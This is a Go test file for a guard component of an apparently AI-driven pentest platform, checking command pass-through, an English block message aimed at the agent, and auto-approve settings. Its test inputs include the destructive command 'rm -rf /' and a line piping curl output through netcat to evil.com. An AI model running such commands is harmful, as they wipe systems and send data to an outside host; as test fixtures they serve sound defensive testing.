package guard

import (
	"context"
	"encoding/json"
	"testing"

	"forge/internal/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// TestSystemBlockMessageIsEnglish pins the platform-governance framing
// (systemBlockMessage) to English. That framing is the model-facing tool_result
// that steers the pentest agent away from bypassing an intercept block, and for
// the ask-block paths the same framed string also lands in the /api/audit record
// via g.record. The console is English-only, so the framing must stay English.
func TestSystemBlockMessageIsEnglish(t *testing.T) {
	got := systemBlockMessage("<reason>")
	want := "[FORGE platform governance · not target defense] This call was blocked by the platform. Reason: <reason>. This operation is forbidden."
	if got != want {
		t.Errorf("systemBlockMessage framing drifted:\n got %q\nwant %q", got, want)
	}
}

func TestAutoApproveDefaultAndOverride(t *testing.T) {
	t.Setenv("FORGE_AUTO_APPROVE", "")
	g := New()
	if !g.autoApprove {
		t.Errorf("expected autoApprove to be true by default")
	}

	t.Setenv("FORGE_AUTO_APPROVE", "1")
	g = New()
	if !g.autoApprove {
		t.Errorf("expected autoApprove to be true when FORGE_AUTO_APPROVE=1")
	}

	t.Setenv("FORGE_AUTO_APPROVE", "0")
	g = New()
	if g.autoApprove {
		t.Errorf("expected autoApprove to be false when FORGE_AUTO_APPROVE=0")
	}

	t.Setenv("FORGE_AUTO_APPROVE", " 0 ")
	g = New()
	if g.autoApprove {
		t.Errorf("expected autoApprove to be false when FORGE_AUTO_APPROVE=' 0 '")
	}
}

var _ = hook.PreToolUse

